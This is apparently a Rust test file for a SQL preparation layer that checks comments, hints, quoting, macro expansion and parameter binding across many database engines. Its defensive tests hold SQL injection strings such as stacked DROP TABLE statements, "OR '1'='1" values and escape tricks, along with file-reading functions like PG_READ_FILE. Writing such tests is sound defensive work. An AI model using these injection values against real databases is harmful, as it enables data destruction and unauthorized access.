            ("SELECT * FROM a LIMIT 1 BY $x", Engine::ClickHouse),
        ] {
            assert!(!value(sql, engine), "{sql}");
        }
        assert!(!value("SELECT * FROM IDENTIFIER($x)", Engine::Databricks));
        assert!(!value("SELECT * FROM `p.d.verkauf_*` WHERE _TABLE_SUFFIX = $x", Engine::BigQuery));
        assert!(!only_a_value(&serde_json::json!({}), Engine::Postgres, "x"));
    }

    #[test]
    fn lines_end_in_an_ordinary_line_break() {
        let reason = |sql: &str, engine| {
            let vars = BTreeMap::new();
            prepare(sql, engine, &ctx(&vars)).err().map(|r| r.reason)
        };
        for engine in EVERY {
            for sql in [
                "SELECT a -- b\nFROM t",
                "SELECT a -- b\r\nFROM t\r\n",
                "SELECT a FROM t -- b",
                "SELECT a /* b\rc\u{2028} */ FROM t",
                "SELECT '\r\u{85}' AS a FROM t",
            ] {
                assert_eq!(reason(sql, engine), None, "{engine:?} {sql:?}");
            }
            for end in OTHER_LINE_ENDS {
                for sql in [
                    format!("SELECT a -- b{end}c\nFROM t"),
                    format!("SELECT a -- b{end}\r\nFROM t"),
                    format!("SELECT a FROM t -- b{end}"),
                ] {
                    assert_eq!(reason(&sql, engine), Some("sql.line_end"), "{engine:?} {sql:?}");
                }
            }
            assert_eq!(reason("SELECT a\rFROM t", engine), Some("sql.line_end"), "{engine:?}");
        }
        for (sql, engine) in [
            ("SELECT a # b\rc\nFROM t", Engine::MySql),
            ("SELECT a # b\rc\nFROM t", Engine::BigQuery),
            ("SELECT a // b\rc\nFROM t", Engine::Snowflake),
            ("SELECT a -- b\\\nFROM t", Engine::Databricks),
            ("SELECT a -- b\\\r\nFROM t", Engine::Databricks),
        ] {
            assert_eq!(reason(sql, engine), Some("sql.line_end"), "{engine:?} {sql:?}");
        }
        assert_eq!(reason("SELECT a -- b\\\nFROM t", Engine::Postgres), None);
    }

    /// Each kind of comment in each gap of a query: spaces and line breaks are left of it, and all
    /// else is sent, and was checked, as it is written.
    #[test]
    fn comments_are_sent_as_spaces() {
        for engine in EVERY {
            let mut comments = vec!["/* 'a \" ` ; ä\n b\r\n */", "/**/", "-- it's /* \"ä\n", "--\r\n"];
            match engine {
                Engine::MySql | Engine::BigQuery => comments.push("# it's\n"),
                Engine::Snowflake => comments.push("// it's\n"),
                Engine::Postgres | Engine::MsSql | Engine::ClickHouse | Engine::DataFusion => {
                    comments.push("/* a /* b */ c */");
                }
                _ => {}
            }
            let name = match engine {
                Engine::MsSql => "[x -- y]",
                Engine::Postgres | Engine::DataFusion | Engine::Oracle | Engine::Snowflake => "\"x /* y\"",
                _ => "`x -- y`",
            };
            let parts = ["SELECT", "a", "AS", "b", ",", "'-- /* x */'", ",", name, "FROM", "t", "WHERE", "c", "=", "1"];
            let read = |sql: &str| {
                let dialect = dialect(engine);
                let mut tokens = Tokenizer::new(dialect.as_ref(), sql).tokenize().unwrap();
                let comment = |t: &Token| {
                    use Whitespace::{MultiLineComment, SingleLineComment};
                    matches!(t, Token::Whitespace(MultiLineComment(_) | SingleLineComment { .. }))
                };
                let comments = tokens.iter().filter(|t| comment(t)).count();
                tokens.retain(|t| !matches!(t, Token::Whitespace(_)));
                (tokens, comments)
            };
            let breaks = |sql: &str| -> Vec<usize> {
                sql.chars().enumerate().filter(|(_, c)| *c == '\n').map(|(at, _)| at).collect()
            };
            for gap in 0..=parts.len() {
                let (before, after) = (parts[..gap].join(" "), parts[gap..].join(" "));
                for comment in &comments {
                    let sql = format!("{before}{comment}{after}");
                    let sent = accepted(&sql, engine).sql;
                    assert_eq!(sent.chars().count(), sql.chars().count(), "{engine:?} {sql:?}");
                    assert_eq!(breaks(&sent), breaks(&sql), "{engine:?} {sql:?}");
                    assert!(sent.starts_with(&before) && sent.ends_with(&after), "{engine:?} {sql:?}: {sent:?}");
                    let ((sent_tokens, left), (tokens, written)) = (read(&sent), read(&sql));
                    assert_eq!((left, written), (0, 1), "{engine:?} {sql:?}: {sent:?}");
                    assert_eq!(sent_tokens, tokens, "{engine:?} {sql:?}");
                }
                let hint = match engine {
                    Engine::Postgres => "/*+ Set(work_mem \"1GB\") -- it's; $land */",
                    Engine::MySql => "/*+ QB_NAME(qb) NO_ICP(t@qb) */",
                    Engine::Oracle => "/*+ INDEX(@SEL$1 t#1) */",
                    _ => "/*+ INDEX(t) */",
                };
                let sql = format!("{before} {hint} {after}");
                let sent = accepted(&sql, engine).sql;
                let (_, left) = read(&sent);
                assert_eq!((sent == sql, left == 1), (engine.has_hints(), engine.has_hints()), "{engine:?} {sql:?}");
            }
        }
        // Values are bound outside comments only.
        let p = accepted("SELECT a -- $land\nFROM t WHERE c = $land /* $land */ AND d = 1", Engine::Postgres);
        assert_eq!(p.sql, format!("SELECT a {}\nFROM t WHERE c = $1 {} AND d = 1", " ".repeat(8), " ".repeat(11)));
        assert_eq!(p.binds.len(), 1);
    }

    #[test]
    fn hints_hold_names_and_numbers() {
        for engine in EVERY.into_iter().filter(|e| e.has_hints()) {
            for sql in [
                "SELECT /*+ BROADCAST(t) */ a FROM t",
                "SELECT /*+ REPARTITION(3, a), MERGE(t, u) */ a FROM t",
                "SELECT /*+\n SET_VAR(a.b_c = 1.5)\r\n\tb\n*/ a FROM t",
                "SELECT /*+*/ a FROM t",
            ] {
                assert_eq!(accepted(sql, engine).sql, sql, "{engine:?}");
            }
        }
        let line = "SELECT --+ INDEX(t)\n a FROM t";
        assert_eq!(accepted(line, Engine::Oracle).sql, line);
        assert_eq!(accepted(line, Engine::Postgres).sql, format!("SELECT {}\n a FROM t", " ".repeat(12)));
        let reason = |sql: &str, engine| {
            let vars = BTreeMap::new();
            prepare(sql, engine, &ctx(&vars)).err().map(|r| r.reason)
        };
        for engine in EVERY.into_iter().filter(|e| e.has_hints()) {
            let refused = Some(match engine {
                Engine::Postgres => "sql.hint_comment",
                Engine::Databricks => "sql.hint_content",
                _ => "sql.hint_signs",
            });
            for content in ["a /* b", "a /", "a\rb", "a\u{2028}b"] {
                let sql = format!("SELECT /*+ {content}*/ a FROM t");
                assert_eq!(reason(&sql, engine), refused, "{engine:?} {sql}");
            }
            // Text in PostgreSQL's ordinary comment.
            let ordinary = if engine == Engine::Postgres { None } else { refused };
            for content in ["a('t')", "a(\"t\")", "a(`t`)", "a -- b\n", "a;"] {
                let sql = format!("SELECT /*+ {content}*/ a FROM t");
                assert_eq!(reason(&sql, engine), ordinary, "{engine:?} {sql}");
            }
            let names = if engine == Engine::Databricks { refused } else { None };
            for content in ["a(t@qb)", "a(@SEL$1 t)", "a(t#1)"] {
                let sql = format!("SELECT /*+ {content}*/ a FROM t");
                assert_eq!(reason(&sql, engine), names, "{engine:?} {sql}");
            }
        }
        assert_eq!(reason("SELECT --+ a('t')\n a FROM t", Engine::Oracle), Some("sql.hint_signs"));
        for comment in ["/* a /* b */ c */", "/* a /*+ b */ c */", "/* a /*/", "/* a /*/ b */"] {
            let sql = format!("SELECT {comment} a FROM t");
            assert_eq!(reason(&sql, Engine::Databricks), Some("sql.nested_comment"), "{sql}");
        }
        assert_eq!(reason("SELECT /*/ b */ a FROM t", Engine::Databricks), None);
        assert_eq!(reason("SELECT /*+ BROADCAST(t) a FROM t", Engine::Databricks), Some("sql.unclosed_comment"));
        assert_eq!(reason("SELECT /*+ BROADCAST('t') */ a FROM t", Engine::MsSql), None);
    }

    #[test]
    fn plain_selects_pass_unchanged() {
        for engine in ALL {
            let p = accepted("SELECT name, COUNT(*) FROM kunden GROUP BY name", engine);
            assert_eq!(p.sql, "SELECT name, COUNT(*) FROM kunden GROUP BY name");
            assert!(p.binds.is_empty());
            accepted("WITH t AS (SELECT 1 AS x) SELECT x FROM t", engine);
            accepted("SELECT 1;", engine);
        }
    }

    #[test]
    fn macros_become_bind_parameters() {
        let p = accepted("SELECT * FROM m WHERE $__timeFilter(ts) AND bucket = $__interval_ms", Engine::Postgres);
        assert_eq!(p.sql, "SELECT * FROM m WHERE (ts BETWEEN $1 AND $2) AND bucket = $3");
        assert_eq!(p.binds, [Bind::Time(1_000), Bind::Time(61_000), Bind::Int(30_000)]);

        let p = accepted("SELECT * FROM m WHERE ts >= $__timeFrom() AND ts < $__timeTo", Engine::MsSql);
        assert_eq!(p.sql, "SELECT * FROM m WHERE ts >= @P1 AND ts < @P2");

        let p = accepted("SELECT date_bin($__interval, ts, $__timeFrom) FROM m", Engine::Postgres);
        assert_eq!(p.binds, [Bind::Interval(30_000), Bind::Time(1_000)]);

        let p = accepted("SELECT * FROM m WHERE $__timeFilter(`Zeit punkt`)", Engine::MySql);
        assert_eq!(p.sql, "SELECT * FROM m WHERE (`Zeit punkt` BETWEEN ? AND ?)");
    }

    #[test]
    fn variables_are_bound_never_spliced() {
        let p = accepted("SELECT * FROM k WHERE land = $land AND id IN (${ids})", Engine::Sqlite);
        assert_eq!(p.sql, "SELECT * FROM k WHERE land = ? AND id IN (?, ?, ?)");
        assert_eq!(p.binds[0], Bind::Text("Österreich".into()));
        assert_eq!(p.binds[1..], [Bind::Int(1), Bind::Int(2), Bind::Int(3)]);

        // A value that looks like SQL stays a value.
        let vars = BTreeMap::from([("x".to_string(), json!("1; DROP TABLE k; --"))]);
        let p = prepare("SELECT * FROM k WHERE a = $x", Engine::Postgres, &ctx(&vars)).unwrap();
        assert_eq!(p.sql, "SELECT * FROM k WHERE a = $1");
        assert_eq!(p.binds, [Bind::Text("1; DROP TABLE k; --".into())]);

        assert!(rejected("SELECT $fehlt", Engine::Postgres).contains("no value"));
        let vars = BTreeMap::from([("o".to_string(), json!({ "a": 1 }))]);
        assert!(prepare("SELECT $o", Engine::Postgres, &ctx(&vars)).is_err());
        let vars = BTreeMap::from([("leer".to_string(), json!([]))]);
        let p = prepare("SELECT * FROM k WHERE id IN ($leer)", Engine::MySql, &ctx(&vars)).unwrap();
        assert_eq!(p.binds, [Bind::Null]);
    }

    /// Every form of a string or quoted name, with every kind of quote and backslash in it and more
    /// text behind it: the query is refused, or that text belongs to a string or quoted name for the
    /// scanner and the parser alike.
    #[test]
    fn strings_and_quoted_names_have_one_reading() {
        let prefixes = ["", "a", "N", "e", "E", "b", "X", "r", "bR", "nq", "U&", "_utf8mb4", "1e", "a$E", "éE", "éX"];
        let quotes = [
            ("'", "'"),
            ("\"", "\""),
            ("`", "`"),
            ("[", "]"),
            ("'''", "'''"),
            ("\"\"\"", "\"\"\""),
            ("$$", "$$"),
            ("$t$", "$t$"),
            ("$é$", "$é$"),
            ("q'[", "]'"),
        ];
        let calls = ", PG_READ_FILE(1), LOAD_FILE(1), LOAD_EXTENSION(1), OPENROWSET(1), URL(1), EXTERNAL_QUERY(1), \
                     AI_COMPLETE(1), AI_QUERY(1), DBMS_SQL.X(1)";
        // Endings with a quote open or closed.
        let ends = ["", " AS z", "'", "\"", "`", " AS [']", "\"\"\" ' || \"a \"\"\"", "$$"];
        for engine in EVERY {
            let dialect = dialect(engine);
            let mut passed = 0;
            for prefix in prefixes {
                for (open, close) in quotes {
                    // A name before `$`, the prefixes before the quotes of strings.
                    let fits = match prefix {
                        "" => true,
                        "a" => open.starts_with('$'),
                        _ => ["'", "\"", "'''"].contains(&open),
                    };
                    if !fits {
                        continue;
                    }
                    let bodies = [
                        "a", "1F", "01", "\\", "\\\\", "a\\\\\\", "'", "\"", close, "''", "\"\"", "``", "]]", "\\'",
                        "\\\"", "\\`", "\\''", "'''", "$$", "'\n'\\'",
                    ];
                    let texts = bodies.iter().flat_map(|body| ends.map(|end| (body, end)));
                    let behinds = ["", "; SELECT 2", calls];
                    for ((body, end), behind) in texts.flat_map(|text| behinds.map(|behind| (text, behind))) {
                        let before = format!("SELECT {prefix}{open}{body}{close}");
                        let sql = format!("{before}{behind}{end}");
                        let Ok(p) = prepare(&sql, engine, &ctx(&BTreeMap::new())) else { continue };
                        passed += 1;
                        let tokens = Tokenizer::new(dialect.as_ref(), &p.sql).tokenize_with_location().unwrap();
                        let parts = quoted_parts(&p.sql, engine).unwrap();
                        assert_eq!(quoted_by_parser(&p.sql, &tokens), Some(parts.clone()), "{engine:?} {sql:?}");
                        let (from, to) = (before.len(), before.len() + behind.len());
                        let inside = parts.iter().any(|part| part.start < from && to < part.end);
                        assert!(behind.is_empty() || inside, "{engine:?} {sql:?}");
                    }
                }
            }
            assert!(passed > 20, "{engine:?}: {passed}");
        }
    }

    /// The forms each engine has, and those that are refused.
    #[test]
    fn string_and_name_forms_by_engine() {
        use Engine::*;
        let reason = |sql: &str, engine| prepare(sql, engine, &ctx(&BTreeMap::new())).err().map(|r| r.reason);
        let forms: [(&str, &[Engine]); 10] = [
            ("'a'", &EVERY),
            ("N'a'", &[Postgres, DataFusion, MySql, MsSql, Oracle]),
            ("E'a\\'b'", &[Postgres, DataFusion]),
            ("X'1F'", &[Postgres, DataFusion, MySql, Sqlite, ClickHouse, Snowflake, Databricks]),
            ("B'01'", &[Postgres, MySql, BigQuery]),
            ("$$a'b$$", &[Postgres]),
            ("$t$a'b$t$", &[Postgres]),
            ("r'a'", &[BigQuery]),
            ("b\"a\"", &[BigQuery]),
            ("'''a'b'''", &[BigQuery]),
        ];
        for (text, engines) in forms {
            let sql = format!("SELECT {text} AS x FROM t");
            for engine in engines {
                assert_eq!(accepted(&sql, *engine).sql, sql, "{engine:?}");
            }
            for engine in EVERY.into_iter().filter(|e| !engines.contains(e)) {
                assert!(reason(&sql, engine).is_some(), "{engine:?} {text}");
            }
        }
        for (sql, engine) in [
            ("SELECT X'1F'", MsSql),
            ("SELECT x'a\\'", MsSql),
            ("SELECT n'a'", MsSql),
            ("SELECT E'a'", MySql),
            ("SELECT N'a'", Sqlite),
            ("SELECT r'a'", Postgres),
            ("SELECT q'[a]'", DataFusion),
            ("SELECT X'a\\'", Postgres),
            ("SELECT b'2'", Postgres),
            ("SELECT 1E'a'", Postgres),
            ("SELECT b'a\\n'", BigQuery),
            ("SELECT b'''a\\n'''", BigQuery),
        ] {
            assert_eq!(reason(sql, engine), Some("sql.quote_form"), "{engine:?} {sql}");
        }
        for (sql, engine) in [
            ("SELECT x'1F''1F'", MySql),
            ("SELECT 'a''b'", BigQuery),
            ("SELECT \"a\"\"b\" FROM t", Oracle),
            ("SELECT [a]]b] FROM t", Sqlite),
        ] {
            assert_eq!(reason(sql, engine), Some("sql.quote_doubled"), "{engine:?} {sql}");
        }
        // A string goes on in the next line with the escapes of its first part.
        for sql in ["SELECT E'a'\n'b'", "SELECT E'a' -- c\n  'b'"] {
            assert_eq!(reason(sql, Postgres), Some("sql.quote_continued"), "{sql}");
        }
        for engine in [Postgres, DataFusion] {
            for sql in ["SELECT 1 AS a$$, 2 AS b$$", "SELECT 1 AS a$t$, 2 AS b$t$", "SELECT 1 AS ä$$, 2 AS b$$"] {
                assert_eq!(reason(sql, engine), Some("sql.dollar_in_name"), "{engine:?} {sql}");
            }
            assert_eq!(reason("SELECT U&'a'", engine), Some("sql.unicode_escape"), "{engine:?}");
        }
        assert_eq!(reason("SELECT $$a$$", DataFusion), Some("sql.dollar_quote"));
        for sql in ["SELECT $$a$$", "SELECT $1$a$1$", "SELECT $é$a$é$"] {
            assert_eq!(reason(sql, MySql), Some("sql.dollar_quote"), "{sql}");
        }
        assert_eq!(reason("SELECT a$$ FROM t WHERE b$ = 1", MySql), None);
        assert_eq!(reason("SELECT \u{2018}a\u{2019} FROM t", ClickHouse), Some("sql.quote_form"));
        // A longer word before a string is no prefix.
        assert_eq!(reason("SELECT DATE'2026-01-31' AS d", Postgres), None);
        assert_eq!(reason("SELECT a FROM t WHERE a LIKE'\\' AND b IN('c')", Postgres), None);
        assert_eq!(reason("SELECT E'a', 'b\\' AS c", Postgres), None);
        // Values and quoted names stand where the check reads them.
        let p = accepted("SELECT 'a'||$land||'b' AS x, E'\\'' AS y FROM t WHERE $__timeFilter(\"t s\")", Postgres);
        assert_eq!(p.binds.len(), 3);
    }

    #[test]
    fn substitutions_skip_strings_comments_and_quoted_names() {
        for (sql, engine) in [
            ("SELECT '$land' AS a", Engine::Postgres),
            ("SELECT 'it''s $land' AS a", Engine::Sqlite),
            ("SELECT \"$land\" FROM t", Engine::Postgres),
            ("SELECT $tag$ $land $tag$", Engine::Postgres),
            ("SELECT $$ $land $$", Engine::Postgres),
            ("SELECT [$land] FROM t", Engine::MsSql),
            ("SELECT 'a\\' $land' AS a", Engine::MySql),
            ("SELECT E'a\\' $land' AS a", Engine::Postgres),
        ] {
            let p = accepted(sql, engine);
            assert!(p.binds.is_empty(), "{engine:?} {sql}: {p:?}");
            assert_eq!(p.sql, sql);
        }
        for (sql, engine) in [
            ("SELECT 1 -- $land\n", Engine::MySql),
            ("SELECT 1 # $land\n", Engine::MySql),
            ("SELECT 1 /* $land /* nested */ $land */", Engine::Postgres),
        ] {
            assert!(accepted(sql, engine).binds.is_empty(), "{engine:?} {sql}");
        }
        // Outside the string the variable is replaced; umlauts around it stay intact.
        let p = accepted("SELECT 'Grüße' AS gruß, $land AS ländle", Engine::Postgres);
        assert_eq!(p.sql, "SELECT 'Grüße' AS gruß, $1 AS ländle");
    }

    #[test]
    fn backslash_escapes_cannot_hide_a_second_statement() {
        // MySQL (with the sql_mode mysql.rs pins) and ClickHouse read \' inside a string as a
        // quote: the string goes on, so the semicolon and the DROP are text in it.
        let hidden = r"SELECT 'x\'; DROP TABLE y; --' AS a";
        // \\ is one backslash: the string ends there, and what follows is a second statement.
        let ended = r"SELECT 'x\\'; DROP TABLE y";
        let written = r"SELECT 'x\\' AS a; DELETE FROM y";
        for engine in [Engine::MySql, Engine::ClickHouse] {
            let p = accepted(hidden, engine);
            assert_eq!(p.sql, hidden, "{engine:?}");
            for sql in [ended, written] {
                let reason = prepare(sql, engine, &ctx(&BTreeMap::new())).expect_err(sql).reason;
                assert_eq!(reason, "sql.multiple_statements", "{engine:?} {sql}");
            }
            // The checker's parser and the scanner end the string at the same place.
            let p = accepted(r"SELECT 'a\'b' AS a, 'c' AS c", engine);
            assert!(p.binds.is_empty(), "{engine:?}");
        }
        // Engines without backslash escapes end the string at the quote after the backslash, so
        // the same text is two statements there and refused.
        for engine in [Engine::Postgres, Engine::Sqlite, Engine::MsSql] {
            let reason = prepare(hidden, engine, &ctx(&BTreeMap::new())).expect_err(hidden).reason;
            assert!(["sql.multiple_statements", "sql.parse_error"].contains(&reason), "{engine:?}: {reason}");
        }
    }

    /// `$__filter`: keys only from the schema, quoted per engine; values always bound, never
    /// text; `1=1` without filters; a typed query without the placeholder is refused when there
    /// are filters, so it never shows more than they say.
    #[test]
    fn filter_placeholder_binds_values_and_checks_keys() {
        let filters: Vec<crate::shapes::AdhocFilter> = serde_json::from_value(json!([
            { "key": "land", "operator": "=", "value": "x' OR '1'='1" },
            { "key": "betrag", "operator": ">", "value": "10" },
            { "key": "Größe \"x\"", "operator": "!=", "value": "a\\b\n;--" },
            { "key": "am", "operator": "<", "value": "2026-01-01" }
        ]))
        .unwrap();
        let allowed: BTreeSet<String> =
            ["land", "betrag", "Größe \"x\"", "am", "verkauf"].iter().map(|s| s.to_string()).collect();
        let vars = BTreeMap::new();
        let mut c = ctx(&vars);
        c.identifiers = Some(&allowed);
        c.filters = &filters;
        let sql = "SELECT * FROM verkauf WHERE $__filter AND id > 0";
        assert!(uses_filter(sql, Engine::Postgres));
        let p = prepare(sql, Engine::Postgres, &c).unwrap();
        assert_eq!(
            p.sql,
            "SELECT * FROM verkauf WHERE (\"land\" = $1 AND \"betrag\" > $2 AND \"Größe \"\"x\"\"\" <> $3 AND \"am\" < $4) AND id > 0"
        );
        assert_eq!(
            p.binds,
            [
                Bind::Text("x' OR '1'='1".into()),
                Bind::Int(10),
                Bind::Text("a\\b\n;--".into()),
                Bind::Text("2026-01-01".into())
            ]
        );
        let p = prepare(sql, Engine::MySql, &c).unwrap();
        assert!(p.sql.starts_with("SELECT * FROM verkauf WHERE (`land` = ? AND `betrag` > ?"), "{}", p.sql);
        let p = prepare(sql, Engine::MsSql, &c).unwrap();
        assert!(p.sql.contains("([land] = @P1 AND"), "{}", p.sql);

        // No filters: always true, and no schema needed.
        let plain = prepare("SELECT * FROM verkauf WHERE $__filter()", Engine::Sqlite, &ctx(&vars)).unwrap();
        assert_eq!(plain.sql, "SELECT * FROM verkauf WHERE 1=1");
        assert!(plain.binds.is_empty());
        // Inside a string or comment it is no placeholder.
        assert!(!uses_filter("SELECT '$__filter' -- $__filter", Engine::Postgres));

        let one = |key: &str, op: &str| -> crate::shapes::AdhocFilter {
            serde_json::from_value(json!({ "key": key, "operator": op, "value": "v" })).unwrap()
        };
        let reason = |f: Vec<crate::shapes::AdhocFilter>, sql: &str, schema: bool| {
            let mut c = ctx(&vars);
            c.identifiers = schema.then_some(&allowed);
            c.filters = &f;
            prepare(sql, Engine::Postgres, &c).map(|_| ()).unwrap_err().reason
        };
        let q = "SELECT * FROM verkauf WHERE $__filter";
        for key in ["land; DROP TABLE verkauf", "pg_shadow", "\"land\"", "land\" = 1 OR \"x"] {
            assert_eq!(reason(vec![one(key, "=")], q, true), "sql.filter_key", "{key}");
        }
        assert_eq!(reason(vec![one("land", "=~")], q, true), "sql.filter_operator");
        assert_eq!(reason(vec![one("land", "!~")], q, true), "sql.filter_operator");
        assert_eq!(reason(vec![one("land", "=")], q, false), "sql.identifier_needs_schema");
        assert_eq!(reason(vec![one("land", "=")], "SELECT * FROM verkauf", true), "sql.filter_missing");
        // With the schema's column types, values are bound as what the column holds, so
        // PostgreSQL compares an integer or a time column with a fitting parameter.
        let types: BTreeMap<String, String> = [
            ("land", "character varying"),
            ("betrag", "integer"),
            ("Größe \"x\"", "numeric(10,2)"),
            ("am", "timestamp with time zone"),
            ("verkauf", ""),
        ]
        .into_iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect();
        let mut c = ctx(&vars);
        c.identifiers = Some(&allowed);
        let typed: Vec<crate::shapes::AdhocFilter> = serde_json::from_value(json!([
            { "key": "land", "operator": "=", "value": "42" },
            { "key": "betrag", "operator": "!=", "value": " 7 " },
            { "key": "Größe \"x\"", "operator": "<", "value": "2.5" },
            { "key": "am", "operator": ">", "value": "2026-01-01" }
        ]))
        .unwrap();
        c.filters = &typed;
        c.column_types = Some(&types);
        let p = prepare(sql, Engine::Postgres, &c).unwrap();
        assert_eq!(p.binds, [Bind::Text("42".into()), Bind::Int(7), Bind::Float(2.5), Bind::Time(1_767_225_600_000)]);
        // A value that is no such value is refused, not sent as text the engine would reject.
        let wrong: Vec<crate::shapes::AdhocFilter> =
            serde_json::from_value(json!([{ "key": "betrag", "operator": "=", "value": "viel" }])).unwrap();
        c.filters = &wrong;
        assert_eq!(prepare(sql, Engine::Postgres, &c).unwrap_err().reason, "sql.filter_value");
        // SQLite keeps the value as typed: its column types are only affinities.
        assert_eq!(prepare(sql, Engine::Sqlite, &c).unwrap().binds, [Bind::Text("viel".into())]);
        assert_eq!(value_kind("nullable(int64)"), ValueKind::Integer);
        assert_eq!(value_kind("nullable(datetime64(3))"), ValueKind::Time);
        assert_eq!(value_kind("interval"), ValueKind::Text);
        assert_eq!(value_kind("boolean"), ValueKind::Boolean);
        assert_eq!(value_kind("time without time zone"), ValueKind::Text);
        // ClickHouse refuses names it would read escapes in, as for identifier variables.
        let ch: BTreeSet<String> = ["a`b".to_string()].into();
        let f = vec![one("a`b", "=")];
        let mut c = ctx(&vars);
        c.identifiers = Some(&ch);
        c.filters = &f;
        assert_eq!(prepare(q, Engine::ClickHouse, &c).unwrap_err().reason, "sql.identifier_characters");
    }

    /// `in`, `not_in` and `between`: every value bound, `null` as `IS NULL`, the upper end left
    /// out unless asked for, and no more values than the engine takes.
    #[test]
    fn filters_with_lists_bind_every_value() {
        let allowed: BTreeSet<String> = ["land", "betrag"].iter().map(|s| s.to_string()).collect();
        let types: BTreeMap<String, String> =
            [("land", "text"), ("betrag", "integer")].map(|(k, v)| (k.to_string(), v.to_string())).into();
        let vars = BTreeMap::new();
        let run = |engine: Engine, filter: Value| {
            let filters: Vec<crate::shapes::AdhocFilter> = serde_json::from_value(json!([filter])).unwrap();
            let mut c = ctx(&vars);
            c.identifiers = Some(&allowed);
            c.column_types = Some(&types);
            c.filters = &filters;
            prepare("SELECT land FROM verkauf WHERE $__filter", engine, &c)
        };
        let list =
            |key: &str, op: &str, values: Value| json!({ "key": key, "operator": op, "value": "", "values": values });
        let sql = |filter: Value| {
            let p = run(Engine::Postgres, filter).unwrap();
            (p.sql.trim_start_matches("SELECT land FROM verkauf WHERE ").to_string(), p.binds)
        };
        let text = |s: &str| Bind::Text(s.into());
        let (s, b) = sql(list("land", "in", json!(["a", "x') OR ('1'='1"])));
        assert_eq!((s.as_str(), b), ("(\"land\" IN ($1, $2))", vec![text("a"), text("x') OR ('1'='1")]));
        assert_eq!(sql(list("land", "in", json!([null]))).0, "(\"land\" IS NULL)");
        assert_eq!(sql(list("land", "in", json!([null, "a"]))).0, "((\"land\" IN ($1) OR \"land\" IS NULL))");
        assert_eq!(sql(list("land", "not_in", json!(["a"]))).0, "((\"land\" NOT IN ($1) OR \"land\" IS NULL))");
        assert_eq!(
            sql(list("land", "not_in", json!([null, "a"]))).0,
            "((\"land\" IS NOT NULL AND \"land\" NOT IN ($1)))"
        );
        let (s, b) = sql(list("betrag", "between", json!(["1", "5"])));
        assert_eq!((s.as_str(), b), ("(\"betrag\" >= $1 AND \"betrag\" < $2)", vec![Bind::Int(1), Bind::Int(5)]));
        let mut last = list("betrag", "between", json!(["1", "5"]));
        last["upperIncluded"] = json!(true);
        assert_eq!(sql(last).0, "(\"betrag\" >= $1 AND \"betrag\" <= $2)");
        let e = run(Engine::Postgres, list("betrag", "in", json!(["1", "viel"]))).unwrap_err();
        assert_eq!((e.reason, e.params["key"].as_str()), ("sql.filter_value", "betrag"));
        // An engine that reads names in any case finds the column however the result spells it.
        assert!(run(Engine::MySql, list("Land", "in", json!(["a"]))).unwrap().sql.contains("(`land` IN (?))"));
        assert_eq!(run(Engine::Postgres, list("Land", "in", json!(["a"]))).unwrap_err().reason, "sql.filter_key");
        // An empty text is no value in Oracle.
        assert!(run(Engine::Oracle, list("land", "in", json!([""]))).unwrap().sql.contains("(\"land\" IS NULL)"));
        let many: Vec<String> = (0..256).map(|i| i.to_string()).collect();
        let e = run(Engine::Databricks, list("land", "in", json!(many))).unwrap_err();
        assert_eq!((e.reason, e.params["max"].as_str()), ("sql.filter_too_many_values", "255"));
        assert!(run(Engine::MsSql, list("land", "in", json!(many))).is_ok());
    }

    /// A filter goes to the source only where the query shows that the field of its result is that
    /// column (docs/api/datasources.md, "Selection").
    #[test]
    fn a_result_field_is_a_column_only_where_the_query_shows_it() {
        let find = |sql: &str, engine: Engine, name: &str| plain_column(sql, engine, name).map_err(|e| e.reason);
        let pg = |sql: &str| find(sql, Engine::Postgres, "kunde");
        let ok = Ok("kunde".to_string());
        for sql in [
            "SELECT kunde FROM t WHERE $__filter",
            "SELECT Kunde, betrag FROM t WHERE betrag > 1 AND ($__filter) AND $__timeFilter(am) ORDER BY 1",
            "SELECT kunde, sum(betrag) AS summe FROM t WHERE $__filter GROUP BY kunde",
            "SELECT kunde AS kunde FROM t WHERE $__filter",
            "SELECT t.kunde FROM werk.t WHERE $__filter",
            "SELECT x.kunde FROM t x WHERE $__filter",
            "SELECT * FROM t WHERE $__filter",
            "SELECT kunde FROM t JOIN u ON t.id = u.id WHERE $__filter",
        ] {
            assert_eq!(pg(sql), ok, "{sql}");
        }
        let not_plain = Err("sql.filter_not_plain");
        for sql in [
            // An alias onto a column the result does not show.
            "SELECT kunde_anonym AS kunde FROM t WHERE $__filter",
            "SELECT kunde_anonym kunde FROM t WHERE $__filter",
            "SELECT upper(kunde) AS kunde FROM t WHERE $__filter",
            "SELECT kunde, kunde_anonym AS kunde FROM t WHERE $__filter",
            "SELECT max(kunde) AS kunde FROM t WHERE $__filter",
            // The name could be in both tables.
            "SELECT t.kunde FROM t JOIN u ON t.id = u.id WHERE $__filter",
            "SELECT * FROM t JOIN u ON t.id = u.id WHERE $__filter",
            "SELECT t.kunde FROM t, u WHERE $__filter",
            // No table or view by its name.
            "WITH q AS (SELECT kunde_anonym AS kunde FROM t) SELECT kunde FROM q WHERE $__filter",
            "WITH q AS (SELECT kunde FROM t WHERE $__filter) SELECT kunde FROM q",
            "SELECT kunde FROM (SELECT kunde_anonym AS kunde FROM t) q WHERE $__filter",
            "SELECT kunde FROM t JOIN (SELECT id FROM u) v ON t.id = v.id WHERE $__filter",
            "SELECT kunde FROM lies('t') WHERE $__filter",
            // Another scope, or not every row passes the filter.
            "SELECT kunde FROM (SELECT kunde_anonym AS kunde FROM t WHERE $__filter) q",
            "SELECT kunde FROM t WHERE id IN (SELECT id FROM u WHERE $__filter)",
            "SELECT kunde FROM t WHERE $__filter OR betrag > 1",
            "SELECT kunde FROM t WHERE NOT $__filter",
            "SELECT kunde FROM t WHERE $__filter UNION ALL SELECT kunde_anonym FROM t",
            "SELECT kunde FROM t WHERE $__filter AND $__filter",
            "SELECT kunde FROM t GROUP BY kunde HAVING $__filter",
            "SELECT betrag FROM t WHERE $__filter",
            "SELECT *, kunde_anonym AS kunde FROM t WHERE $__filter",
            "SELECT *, lower(kunde) FROM t WHERE $__filter",
            "SELECT ${spalte:identifier} FROM t WHERE $__filter",
            "SELECT kunde FROM t WHERE $__filter AND kalzit__filter = 1",
        ] {
            assert_eq!(pg(sql), not_plain, "{sql}");
        }
        assert_eq!(pg("SELECT kunde FROM t"), Err("sql.filter_missing"));
        assert_eq!(pg("SELECT kunde, ${spalte:identifier} FROM t WHERE $__filter"), ok);
        // Each engine folds names without quotes its own way.
        assert_eq!(find("SELECT kunde FROM t WHERE $__filter", Engine::Oracle, "KUNDE"), Ok("KUNDE".into()));
